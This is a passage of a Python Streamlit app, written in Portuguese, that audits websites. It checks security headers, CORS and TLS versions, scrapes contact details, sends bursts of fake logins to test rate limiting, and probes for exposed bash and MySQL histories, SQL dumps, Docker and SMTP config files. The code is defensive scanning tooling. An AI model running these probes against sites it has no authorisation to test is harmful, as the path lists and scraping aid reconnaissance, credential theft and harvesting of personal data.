    alertas = []
    try:
        cabecalhos = {"User-Agent": "Mozilla/5.0"}
        res = requests.get(url, headers=cabecalhos, timeout=4, verify=False)
        
        if res.status_code == 200:
            html = res.text
            
            # Regex para capturar e-mails padrão
            emails = list(set(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', html)))
            # Regex para capturar telefones com indicativo de Portugal (+351) ou formatos comuns
            telefones = list(set(re.findall(r'(?:\+351|00351)?\s?[923][0-9]{8}\b', html)))
            
            if emails:
                alertas.append(f"⚠️ E-mails expostos detetados no código: `{', '.join(emails)}`.")
            if telefones:
                alertas.append(f"⚠️ Contactos telefónicos extraídos: `{', '.join(telefones)}`.")
    except Exception as e:
        return [f"🚨 Falha ao raspar metadados: {str(e)}"]
        
    return alertas if alertas else ["✅ Nenhum dado de contacto óbvio foi exposto em texto limpo no código HTML da página."]

def auditar_cabecalhos_seguranca_owasp(url):
    alertas = []
    try:
        res = requests.get(url, timeout=4, verify=False)
        headers = res.headers
        
        cabecalhos_obrigatorios = {
            "Content-Security-Policy": "Falta o Content-Security-Policy (CSP). Protege contra XSS injetando scripts externos.",
            "X-Content-Type-Options": "Falta X-Content-Type-Options (Protege contra MIME-sniffing de ficheiros disfarçados).",
            "Permissions-Policy": "Falta Permissions-Policy (Não restringe o uso da câmara, microfone ou geolocalização do utilizador pelo site).",
            "Referrer-Policy": "Falta Referrer-Policy (Pode expor URLs internas de administração em cliques para links de fora)."
        }
        
        for header, descricao in cabecalhos_obrigatorios.items():
            if header not in headers:
                alertas.append(f"⚠️ {descricao}")
    except Exception as e:
        return [f"🚨 Falha ao analisar cabeçalhos OWASP: {str(e)}"]
        
    return alertas if alertas else ["✅ Excelente! O servidor implementa todas as políticas estritas de cabeçalhos de segurança OWASP."]

def procurar_documentacao_api_exposta(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Rotas padrão utilizadas por frameworks para documentar APIs
    rotas_api = ["/swagger-ui.html", "/v2/api-docs", "/swagger.json", "/api/docs", "/docs", "/openapi.json"]
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota in rotas_api:
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(keyword in res.text.lower() for keyword in ["swagger", "openapi", "swagger version"]):
                alertas.append(f"🛑 EXPIRAÇÃO DE API: Rota de documentação `{rota}` ativa publicamente! Revela a arquitetura interna do backend.")
        except:
            continue
            
    return alertas if alertas else ["✅ Segurança de API: Nenhuma consola Swagger ou documentação OpenAPI foi localizada em rotas comuns."]

def auditar_limites_forca_bruta(url):
    base_url = url.rstrip('/')
    # Rotas padrão de login em aplicações web e WordPress
    rotas_login = ["/wp-login.php", "/login", "/admin/login", "/index.php/login"]
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    dados_falsos = {"log": "admin_teste_xyz", "pwd": "password_falsa_123"}
    
    for rota in rotas_login:
        try:
            # Envia 3 requisições POST seguidas em milissegundos para testar a reação do servidor
            respostas_status = []
            for _ in range(3):
                res = requests.post(base_url + rota, data=dados_falsos, headers=cabecalhos, timeout=2, verify=False, allow_redirects=False)
                respostas_status.append(res.status_code)
            
            # Se todas as requisições deram 200 OK, o servidor não possui bloqueio de tentativas (Rate Limiting)
            if len(set(respostas_status)) == 1 and respostas_status[0] == 200:
                return [f"⚠️ Vulnerabilidade de Rate Limit: O endpoint `{rota}` aceitou múltiplos acessos seguidos sem bloquear por IP.",
                        "💡 Recomendação: Implemente um módulo de segurança (ex: fail2ban ou plugins como Limit Attempts) no seu Apache/PHP."]
        except:
            continue
            
    return ["✅ Proteção de Autenticação: O servidor barrou, limitou ou redirecionou tentativas rápidas de força bruta."]


def verificar_logs_e_historico_expostos(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros que guardam passos de administração e logs no Linux/Apache
    arquivos_historico = {
        "/.bash_history": "Histórico de Comandos Bash (.bash_history) exposto! Revela todos os comandos digitados no terminal do Linux.",
        "/access.log": "Log de Acessos (access.log) público! Expõe IPs, rotas acedidas e navegadores dos clientes.",
        "/error.log": "Log de Erros (error.log) do Apache público! Revela caminhos internos e falhas na lógica do código.",
        "/.mysql_history": "Histórico do MySQL exposto! Pode conter queries SQL antigas e credenciais em texto limpo."
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in arquivos_historico.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(termo in res.text.lower() for termo in ["cd ", "ls ", "http/1.", "php error"]):
                alertas.append(f"🛑 CRÍTICO: Ficheiro `{descricao}` disponível para leitura pública!")
        except:
            continue
            
    return alertas if alertas else ["✅ Proteção de Histórico: Ficheiros de log internos do Apache e do Linux estão devidamente protegidos."]


def verificar_cifras_tls_obsoletas(url):
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')
    if ":" in hostname:
        hostname = hostname.split(':')[0]
        
    if "localhost" in hostname or "127.0.0.1" in hostname or hostname == "":
        return ["ℹ️ Criptografia Local: Ligações ao localhost não utilizam protocolos TLS/SSL de rede pública externa."]
        
    alertas = []
    # Testar se o site aceita o protocolo TLS 1.0 (Inseguro e obsoleto)
    try:
        contexto_antigo = ssl.SSLContext(ssl.PROTOCOL_TLSv1)
        with socket.create_connection((hostname, 443), timeout=3) as sock:
            with contexto_antigo.wrap_socket(sock, server_hostname=hostname) as ssock:
                alertas.append("🛑 FALHA DE CRIPTOGRAFIA: O servidor aceita ligações utilizando TLS 1.0 (Protocolo obsoleto e vulnerável a interceção).")
    except:
        pass # Se der erro, significa que o servidor recusou com sucesso o protocolo inseguro

    # Testar se o site aceita TLS 1.1
    try:
        contexto_antigo1 = ssl.SSLContext(ssl.PROTOCOL_TLSv1_1)
        with socket.create_connection((hostname, 443), timeout=3) as sock:
            with contexto_antigo1.wrap_socket(sock, server_hostname=hostname) as ssock:
                alertas.append("⚠️ Criptografia Fraca: O servidor aceita ligações utilizando TLS 1.1. Recomenda-se forçar o uso mínimo de TLS 1.2 ou 1.3.")
    except:
        pass
        
    return alertas if alertas else ["✅ Segurança Criptográfica: O servidor recusa com sucesso protocolos TLS obsoletos (TLS 1.0 e 1.1)."]


def verificar_politica_security_txt(url):
    base_url = url.rstrip('/')
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    # Rotas padrão estipuladas pela norma RFC 9116
    rotas_security = ["/.well-known/security.txt", "/security.txt"]
    
    for rota in rotas_security:
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False)
            if res.status_code == 200 and "contact:" in res.text.lower():
                return [f"✅ Norma RFC 9116 Ativa: Ficheiro de política de segurança encontrado em `{rota}`.",
                        f"ℹ️ Diretivas definidas:\n{res.text[:200]}..."]
        except:
            continue
            
    return ["⚠️ Aviso de Conformidade: Falta o ficheiro `security.txt` (Norma RFC 9116 ausente).",
            "💡 Recomendação: Crie um ficheiro em `/.well-known/security.txt` indicando um e-mail de contacto para que investigadores possam reportar brechas de forma segura antes que hackers as explorem."]

def verificar_arquivos_orquestracao_docker(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros de configuração de contentores que nunca devem estar na raiz pública
    arquivos_docker = {
        "/docker-compose.yml": "docker-compose.yml exposto! Revela credenciais, volumes locais e mapeamento de portas de contentores.",
        "/Dockerfile": "Dockerfile exposto! Revela a imagem base do sistema operativo e comandos de provisionamento.",
        "/.dockerignore": ".dockerignore visível publicamente."
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in arquivos_docker.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(termo in res.text.lower() for termo in ["version:", "services:", "image:", "from "]):
                alertas.append(f"🛑 CRÍTICO: Ficheiro `{descricao}` disponível para leitura pública!")
        except:
            continue
            
    return alertas if alertas else ["✅ Segurança Docker: Nenhum ficheiro de orquestração de contentores foi localizado exposto na raiz."]


def auditar_politica_cors_excessiva(url):
    alertas = []
    try:
        res = requests.get(url, timeout=3, verify=False)
        cors_header = res.headers.get("Access-Control-Allow-Origin", "")
        
        # Se o cabeçalho permitir qualquer origem (*) ou refletir origens de forma insegura
        if cors_header == "*":
            alertas.append("⚠️ Configuração Insegura de CORS: O cabeçalho `Access-Control-Allow-Origin` está definido como `*` (Lax).")
            alertas.append("🛑 Risco: Permite que scripts maliciosos de qualquer site leiam respostas assíncronas (AJAX/Fetch) da sua aplicação no navegador do utilizador.")
        elif cors_header:
            alertas.append(f"ℹ️ Política CORS ativa: O servidor definiu a origem permitida como `{cors_header}`.")
    except Exception as e:
        return [f"🚨 Falha ao analisar política de CORS: {str(e)}"]
        
    return alertas if alertas else ["✅ Configuração de CORS Segura: O servidor não expõe origens globais irrestritas nos cabeçalhos HTTP."]


def procurar_arquivos_desenvolvimento_soltos(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros deixados por IDEs (VS Code, PHPStorm) ou dumps esquecidos
    arquivos_ide = {
        "/.vscode/settings.json": "Diretório .vscode exposto! Revela configurações internas do editor e caminhos do sistema.",
        "/dump.sql": "Cópia de segurança de Base de Dados (dump.sql) na raiz pública! Risco crítico de fuga de dados.",
        "/database.sql": "Ficheiro database.sql visível publicamente.",
        "/.idea/workspace.xml": "Metadados do PHPStorm (.idea) expostos."
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in arquivos_ide.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(termo in res.text.lower() for termo in ["{", "insert into", "create table", "xml"]):
                alertas.append(f"🛑 CRÍTICO: Ficheiro `{descricao}` acessível ao público!")
        except:
            continue
            
    return alertas if alertas else ["✅ Ambiente Limpo: Nenhum ficheiro residual de IDE ou dump SQL foi localizado na raiz."]


def verificar_exposicao_config_mailer(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Scripts comuns em PHP onde desenvolvedores configuram credenciais de envio de e-mail (SMTP)
    arquivos_mail = {
        "/mail.php": "Script mail.php detetado na raiz.",
        "/smtp_config.php": "Ficheiro smtp_config.php acessível publicamente! Risco de vazamento de credenciais de e-mail.",
        "/sendmail.php": "Script sendmail.php visível na raiz."
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in arquivos_mail.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(termo in res.text.lower() for termo in ["smtp", "mail->", "host", "username"]):
                alertas.append(f"🛑 CRÍTICO: Ficheiro `{descricao}` expõe configurações ou credenciais ativas do servidor de e-mail!")
        except:
            continue
            
    return alertas if alertas else ["✅ Segurança de Mailer: Nenhuma configuração exposta ou script de e-mail vulnerável detetado."]

# 4. FUNÇÃO DE ANÁLISE HTTP e SEGURANÇA
def analisar_site(url, status_streamlit, dados_anteriores=None, permitir_redirecionamentos=True, validar_ssl=True):

    # SE FOR A PRIMEIRA EXECUÇÃO: Faz todos os testes pesados
    if st.session_state.primeira_execucao or not dados_anteriores:

        # 1. Progresso do SSL
        status_streamlit.update(label="🕵️ [Verificação Completa] - A inspecionar certificado SSL/TLS...", state="running")
        # Executa a nova verificação de infraestrutura SSL
        dados_ssl = extrair_dados_ssl(url)
        time.sleep(0.5) # Pequena pausa apenas para o utilizador conseguir ler o monitor

    else:
        # RONDAS SEGUINTES: Reutiliza os dados estáticos que não mudam a cada segundo
        status_streamlit.update(label="⚡ [Modo Rápido] A reutilizar dados de SSL e Segurança...", state="running")
        dados_ssl = dados_anteriores.get("ssl")

     # 3. Progresso do Tempo de Resposta HTTP
    status_streamlit.update(label="📈 A medir estabilidade e latência HTTP...", state="running")

    inicio = time.time()
    sucesso_conexao = False
    status_code_obtido = 0

    try:

        # NOVO: Descobrir o IP externo de sua casa de forma passiva e rápida
        try:
            # Usamos um timeout muito curto (2s) para não atrasar a aplicação se a API falhar
            ip_externo_resolvido = requests.get("https://icanhazip.com", timeout=2).text.strip()
        except:
            ip_externo_resolvido = "Não foi possível detetar"

        # Extrair apenas o hostname limpo para o socket conseguir resolver
        hostname_limpo = urlparse(url).netloc or url.replace("https://", "").replace("http://", "").split("/")[0]
        try:
            ip_resolvido = socket.gethostbyname(hostname_limpo)
        except:
            ip_resolvido = "Não foi possível resolver"

        # Criar uma identidade visual de navegador real (Chrome no Windows)
        cabecalhos_navegador = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "pt-PT,pt;q=0.9,en;S;q=0.8"
        }
        inicio = time.time()
        # Enviar a requisição simulando o navegador e seguindo redirecionamentos legítimos
        resposta = requests.get(url, 
                                timeout=5, 
                                headers=cabecalhos_navegador, 
                                allow_redirects=permitir_redirecionamentos,
                                verify=validar_ssl
                                ) # Se validar_ssl for False, aceita HTTP e HTTPS quebrado
        
        # Guardar dados de sucesso imediatamente
        sucesso_conexao = True
        status_code_obtido = resposta.status_code        
        tempo_resposta = int((time.time() - inicio) * 1000)

        # CORREÇÃO CRÍTICA: Aceita códigos 2xx (Sucesso), 3xx (Redirecionamento) ou 403 (Apenas Protegido)
        # Se o servidor respondeu rápido com estes códigos, a máquina e o serviço estão online.
        if resposta.status_code in [200, 201, 202, 301, 302, 403]:
            status = "Online"
        else:
            status = "Offline"

        # Se for a primeira execução, processa os cabeçalhos
        if st.session_state.primeira_execucao or not dados_anteriores:

            headers = resposta.headers
            vulnerabilidades = []
        
            if "Strict-Transport-Security" not in headers:
                vulnerabilidades.append(
                    "Falta o cabeçalho HSTS (HTTPS forçado)."
                )
            if "X-Frame-Options" not in headers:
                vulnerabilidades.append(
                    "Falta X-Frame-Options (Risco de Clickjacking)."
                )
            if "Content-Security-Policy" not in headers:
                vulnerabilidades.append(
                    "Falta Content-Security-Policy (CSP ausente)."
                )

            # Alertas baseados nos novos dados de SSL
            if not dados_ssl["valido"]:
                vulnerabilidades.append(f"Erro Crítico de SSL: {dados_ssl['erro']}")
            elif dados_ssl["dias_restantes"] < 15:
                vulnerabilidades.append(f"Aviso SSL: O certificado expira em {dados_ssl['dias_restantes']} dias!")

            # Ajuste de nota dinâmica baseado em invasões possíveis
            if not dados_ssl["valido"] or status == "Offline":
                nota = "F"
            else:
                nota = (
                    "A"
                    if len(vulnerabilidades) == 0
                    else ("B" if len(vulnerabilidades) <= 1 else "C")
                )
        
        else:
            # Mantém os alertas e a nota da primeira ronda
            vulnerabilidades = dados_anteriores.get("alertas", [])
            nota = dados_anteriores.get("nota_seguranca", "B")

        # 4. Finalização
        status_streamlit.update(label="💾 A compilar e a gravar dados no JSON...", state="running")
        
        # Desativa o gatilho após a primeira execução bem-sucedida
        st.session_state.primeira_execucao = False
        
        return {
            "url": url,
            "ip_dominio": ip_resolvido, # <-- Adicionado aqui
            "ip_casa": ip_externo_resolvido,
            "data": datetime.now().strftime("%H:%M:%S"),
            "status": status,
            "codigo_http": status_code_obtido,
            "tempo_resposta_ms": tempo_resposta,
            "nota_seguranca": nota,
            "alertas": vulnerabilidades,
            "ssl": dados_ssl  # Injetado estruturalmente no ficheiro JSON
        }
    except Exception:
        # Falha total de conexão -> OFFLINE
        status_streamlit.update(label="🚨 Erro crítico na ligação HTTP ao servidor.", state="error")
        
        # Se sucesso_conexao for False, codigo_final assume 0 com segurança
        codigo_final = status_code_obtido if sucesso_conexao else 0
        
        
        return {
            "url": url,
            "ip_dominio": "0.0.0.0", # <-- Adicionado aqui para falhas totais
            "ip_casa": "Não foi possível detetar",
            "data": datetime.now().strftime("%H:%M:%S"),
            "status": "Offline",
            "codigo_http": codigo_final,
            "tempo_resposta_ms": 0,
            "nota_seguranca": "F",
            "alertas": ["Servidor inacessível / Quebra de rede"],
            "ssl": dados_ssl
        }


# 5. FUNÇÃO PARA ATUALIZAR OS GRÁFICOS E INTERFACE
def atualizar_interface_grafica():
    dados_filtrados = []
    
    # 1. Tenta carregar o histórico e filtrar pelo URL atual
    if os.path.exists(FICHEIRO_DADOS):
        with open(FICHEIRO_DADOS, "r", encoding="utf-8") as f:
            try:
                dados_historico = json.load(f)
                dados_filtrados = [d for d in dados_historico if d["url"] == url_input]
            except json.JSONDecodeError:
                dados_historico = []

    # === CASO 1: SE JÁ EXISTIREM DADOS (EXECUÇÃO ATIVA) ===
    if dados_filtrados:
        ultima_analise = dados_filtrados[-1]

        with conteudo_dinamico.container():
            # ALERTA VISUAL SEVERO SE ESTIVER OFFLINE
            if ultima_analise["status"] == "Offline":
                st.error(f"🚨🚨 CRÍTICO: O SITE {ultima_analise['url']} ESTÁ OFFLINE! 🚨🚨")

            st.subheader(f"📊 Último Varrimento: {ultima_analise['url']} ({ultima_analise['data']})")

            # Recupera os blocos guardados no JSON com segurança
            info_ssl = ultima_analise.get("ssl", {"valido": False, "emissor": "N/A", "expira_em": "N/A", "dias_restantes": 0})

            # Desenha as 3 colunas com as métricas REAIS extraídas do site
            col1, col2, col3 = st.columns(3)
            
            with col1:
                st.markdown("### 📈 Estabilidade")
                if ultima_analise["status"] == "Online":
                    st.success(f"Status: {ultima_analise['status']} (HTTP {ultima_analise['codigo_http']})")
                else:
                    st.error(f"Status: {ultima_analise['status']} (HTTP {ultima_analise['codigo_http']})")
                st.metric(label="Tempo de Resposta", value=f"{ultima_analise['tempo_resposta_ms']} ms")

                # <<< NOVO: Mostrar o IP do Domínio resolvido >>>
                ip_atual = ultima_analise.get("ip_dominio", "0.0.0.0")
                st.markdown(f"🌐 **IP do Alvo:** `{ip_atual}`")

                # <<< NOVO: Mostrar o seu IP Externo Residencial >>>
                my_ip = ultima_analise.get("ip_casa", "Não detetado")
                st.markdown(f"🏠 **O seu IP Externo:** `{my_ip}`")

            with col2:
                st.markdown("### 🔒 SSL / TLS")
                if info_ssl["valido"]:
                    st.success("🔒 Certificado Válido")
                    st.write(f"**Emissor:** {info_ssl['emissor']}")
                    st.write(f"**Expiração:** {info_ssl['expira_em']}")
                    
                    if info_ssl["dias_restantes"] < 15:
                        st.metric(label="⚠️ Dias Restantes", value=f"{info_ssl['dias_restantes']} dias", delta="- Crítico", delta_color="inverse")
                    else:
                        st.metric(label="Dias Restantes", value=f"{info_ssl['dias_restantes']} dias")
                else:
                    st.error("❌ SSL Inválido ou Inexistente")
                    st.caption(f"Detalhe: {info_ssl.get('erro', 'Desconhecido')}")

            with col3:
                st.markdown("### 🛡️ Segurança Geral")
                st.metric(label="Avaliação Geral", value=ultima_analise["nota_seguranca"])
                if ultima_analise["alertas"]:
                    for alerta in ultima_analise["alertas"]:
                        st.warning(f"⚠️ {alerta}")
                else:
                    st.success("Nenhum alerta de segurança detetado.")

            st.divider()
            st.subheader("📉 Histórico de Tempo de Resposta")
            df = pd.DataFrame(dados_filtrados)
            df_grafico = df[["data", "tempo_resposta_ms"]].set_index("data")
            st.line_chart(df_grafico)

    # === CASO 2: SE NÃO EXISTIREM DADOS (ESTADO INICIAL DE ESPERA) ===
    else:
        with conteudo_dinamico.container():
            st.subheader(f"📊 Painel de Análise Avançada: {url_input}")
            
            # Caixa de texto informativa a ocupar o espaço do gráfico futuro
            st.info("⏳ **A aguardar execução...** Clique em '▶️ Iniciar' na barra lateral para executar a monitorização em tempo real.")
            
            # Desenha as mesmas 3 colunas mas em modo de rascunho (esqueleto cinzento)
            col_mock1, col_mock2, col_mock3 = st.columns(3)
            
            with col_mock1:
                st.markdown("### 📈 Estabilidade")
                st.code("Status: Aguardando...\nLatência: -- ms\nHTTP Código: --", language="text")
                
            with col_mock2:
                st.markdown("### 🔒 SSL / TLS")
                st.code("Certificado: Não validado\nEmissor: --\nDias Restantes: --", language="text")
                
            with col_mock3:
                st.markdown("### 🛡️ Segurança Geral")
                st.code("Avaliação: --\nAlertas: Nenhuns\nVerificação: Inativa", language="text")


# Carrega dados na abertura inicial
atualizar_interface_grafica()

ultima_analise_memoria = None  # Variável temporária para guardar o estado anterior

# ========================================================
# 6. PROCESSAMENTO DOS BOTÕES DE AUDITORIA ON-DEMAND
# ========================================================
if btn_net_docker:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A escanear caminhos à procura de ficheiros docker-compose.yml e Dockerfile...")
            resultados_dk = verificar_arquivos_orquestracao_docker(url_input)
            status_temp.empty()
            st.subheader("📦 Relatório Técnico: Exposição de Infraestrutura Docker & Contentores")
            for res in resultados_dk:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_net_cors:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A analisar os cabeçalhos HTTP à procura de políticas de Cross-Origin Resource Sharing...")
            resultados_co = auditar_politica_cors_excessiva(url_input)
            status_temp.empty()
            st.subheader("🧬 Relatório Técnico: Políticas de CORS (Cross-Origin)")
            for res in resultados_co:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_net_ide:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar a presença de pastas ocultas de IDEs (.vscode, .idea) e dumps SQL...")
            resultados_id = procurar_arquivos_desenvolvimento_soltos(url_input)
            status_temp.empty()
            st.subheader("💻 Relatório Técnico: Resíduos de Desenvolvimento & Dumps SQL")
            for res in resultados_id:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_net_mail:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A varrer scripts comuns à procura de configurações de Mailers PHP...")
            resultados_ml = verificar_exposicao_config_mailer(url_input)
            status_temp.empty()
            st.subheader("📧 Relatório Técnico: Segurança de Configurações de Mailer & SMTP")
            for res in resultados_ml:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_net_ratelimit:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A simular rajada controlada de logins para auditar firewalls de Rate Limit...")
            resultados_rl = auditar_limites_forca_bruta(url_input)
            status_temp.empty()
            st.subheader("💥 Relatório Técnico: Políticas de Proteção contra Força Bruta")
            for res in resultados_rl:
                if "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_net_logs:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A escanear a raiz à procura de ficheiros residuais de logs do Apache/Linux...")
            resultados_lg = verificar_logs_e_historico_expostos(url_input)
            status_temp.empty()
            st.subheader("📄 Relatório Técnico: Exposição de Logs e Históricos de Comandos")
            for res in resultados_lg:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_net_tls:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar chaves SSL contra pacotes de negociação TLS 1.0 e 1.1...")
            resultados_tl = verificar_cifras_tls_obsoletas(url_input)
            status_temp.empty()
            st.subheader("📜 Relatório Técnico: Vulnerabilidades de Criptografia de Canal")
            for res in resultados_tl:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_net_sectxt:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A verificar a existência da rota RFC 9116 security.txt...")
            resultados_st = verificar_politica_security_txt(url_input)
            status_temp.empty()
            st.subheader("🛡️ Relatório Técnico: Conformidade com Políticas de Divulgação Responsável")
            for res in resultados_st:
                if "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_net_htaccess:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar acessibilidade a ficheiros .htaccess e propriedades do Apache...")
            resultados_ht = verificar_arquivos_diretivas_servidor(url_input)
            status_temp.empty()
            st.subheader("⚙️ Relatório Técnico: Configurações de Diretivas de Ambiente")
            for res in resultados_ht:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_net_social:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A raspar o código fonte em busca de dados textuais sensíveis expostos...")
            resultados_so = rastrear_dados_engenharia_social(url_input)
            status_temp.empty()
            st.subheader("📧 Relatório Técnico: Metadados Descobertos (Engenharia Social)")
            for res in resultados_so:
                if "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_net_owasp:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A ler cabeçalhos HTTP estendidos de conformidade com a segurança...")
            resultados_ow = auditar_cabecalhos_seguranca_owasp(url_input)
            status_temp.empty()
            st.subheader("🧩 Relatório Técnico: Mapeamento de Cabeçalhos OWASP")
            for res in resultados_ow:
                if "⚠️" in res: st.warning(res)
                else: st.success(res)            

if btn_net_swagger:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A varrer endpoints comuns à procura de documentação de APIs...")
            resultados_sw = procurar_documentacao_api_exposta(url_input)
            status_temp.empty()
            st.subheader("📜 Relatório Técnico: Consolas de API e Swagger Expostas")
            for res in resultados_sw:
                if "🛑" in res: st.error(res)
                else: st.success(res)

if btn_fuzz_files:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info(f"🔄 A varrer diretórios e a tentar adivinhar ficheiros ocultos em `{url_input}`...")
            
            arquivos_achados = escanear_diretorios_e_arquivos_ocultos(url_input)
            status_temp.empty()  # Apaga o banner azul de carregamento
            
            st.subheader("📂 Relatório Técnico: Ficheiros Ocultos Encontrados (Pré-Live)")
            
            if arquivos_achados:
                st.error(f"⚠️ Alerta de Segurança: Foram descobertos **{len(arquivos_achados)}** ficheiros ocultos que não possuem links na página!")
                
                # Calcular Peso Total
                total_mb = 0.0
                for arq in arquivos_achados:
                    if "MB" in arq["tamanho"]:
                        total_mb += float(arq["tamanho"].replace(" MB", ""))
                    elif "KB" in arq["tamanho"]:
                        total_mb += float(arq["tamanho"].replace(" KB", "")) / 1024
                        
                st.metric(label="📦 Peso Total dos Ficheiros Ocultos", value=f"{total_mb:.2f} MB")
                st.divider()
                
                # Montar a tabela estruturada Pandas
                df_ocultos = pd.DataFrame(arquivos_achados)
                df_ocultos.columns = ["URL do Recurso Oculto", "Método de Deteção", "Tamanho do Ficheiro"]
                st.dataframe(df_ocultos, use_container_width=True, hide_index=True)
            else:
